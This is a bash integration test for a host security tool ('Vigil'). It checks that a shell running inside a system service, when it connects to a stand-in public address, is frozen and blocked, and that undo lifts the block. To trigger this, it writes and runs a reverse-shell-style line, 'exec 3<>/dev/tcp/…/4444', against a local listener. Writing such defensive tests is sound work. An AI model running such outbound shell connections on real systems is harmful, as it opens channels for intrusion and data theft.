#!/usr/bin/env bash
# SPDX-License-Identifier: Apache-2.0
# Phase 2A, enforce mode, server profile: a shell running in a system
# service connects to a public address (a network namespace stands in for
# the internet). Vigil freezes the shell and blocks connections to the address;
# undo lifts the block. block_remote is opt-in: a local rule switches it on.
source "$(dirname "$0")/lib.sh"
chmod 755 /opt/vigil /opt/vigil/bin
vigil_install enforce server
cat >/etc/vigil/rules.d/50-block.toml <<'EOF'
[[rule]]
id = "service_shell_connects_out_blocked"
title = "A shell in a system service connected to a public address (blocked)"
title_tr = "Bir sistem servisindeki kabuk internetteki bir adrese bağlandı (engellendi)"
on = "connect"
severity = "high"
when = 'shell and service and remote.public'
respond = ["freeze", "block_remote"]
EOF
"$BIN_DIR/vigil-core" --check-config --etc /etc/vigil >/tmp/check.txt 2>&1 || fail "local rule rejected: $(cat /tmp/check.txt)"
systemctl restart vigil-core
for _ in $(seq 50); do st=$(V status 2>/dev/null) && grep -q "^vigil-sensor " <<<"$st" && break; sleep 0.2; done
trap 'rm -f /etc/vigil/rules.d/50-block.toml; systemctl stop vt-shell.service 2>/dev/null; systemctl reset-failed vt-shell.service 2>/dev/null; netns_cleanup; vigil_uninstall >/dev/null 2>&1; for p in "${BG_PIDS[@]}"; do pkill -9 -P "$p" 2>/dev/null; kill -9 "$p" 2>/dev/null; done' EXIT
netns_client
R=203.0.113.9
ip addr add 203.0.113.1/24 dev vhost0 && ip -n vclient addr add $R/24 dev vcl0 || fail "could not add the public stand-in address"
start_bg remote ip netns exec vclient python3 -c "
import socket
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind(('$R', 4444)); s.listen(8)
while True:
    c, _ = s.accept()
"
sleep 1
reach() { timeout 2 bash -c "exec 3<>/dev/tcp/$R/4444" 2>/dev/null; }
unreachable() { ! reach; }
reach || fail "the stand-in remote is not reachable before the test"
# The command comes from a file, so only the connect (not the argv) gives it away.
printf 'exec 3<>/dev/tcp/%s/4444\nsleep 300\n' "$R" >/tmp/c.sh
systemd-run --quiet --unit vt-shell bash /tmp/c.sh || fail "could not start the shell service"
wait_until 5 pgrep -f "bash /tmp/c.sh" >/dev/null || fail "shell did not start"
S=$(pgrep -f "bash /tmp/c.sh" | head -1)
wait_until 5 quarantined "$S" || fail "the shell was not contained: $(V decisions -n 5)"
wait_until 10 unreachable || fail "the blocked address is still reachable"
json_decisions | grep -q '"block_addr"' || fail "no block_addr in the decision log: $(V decisions -n 5)"
if command -v nft >/dev/null; then
    nft list set inet vigil blocked_v4 | grep -q "$R" || fail "nft does not show the block: $(nft list table inet vigil)"
fi
id=$(json_cases | python3 -c 'import json,sys; print([c["id"] for l in sys.stdin for c in json.loads(l)["cases"] if "service_shell_connects_out_blocked" in c["rules"]][0])')
V undo --case "$id" >/dev/null || fail "undo failed"
wait_until 10 reach || fail "the address is unreachable after undo"
pass
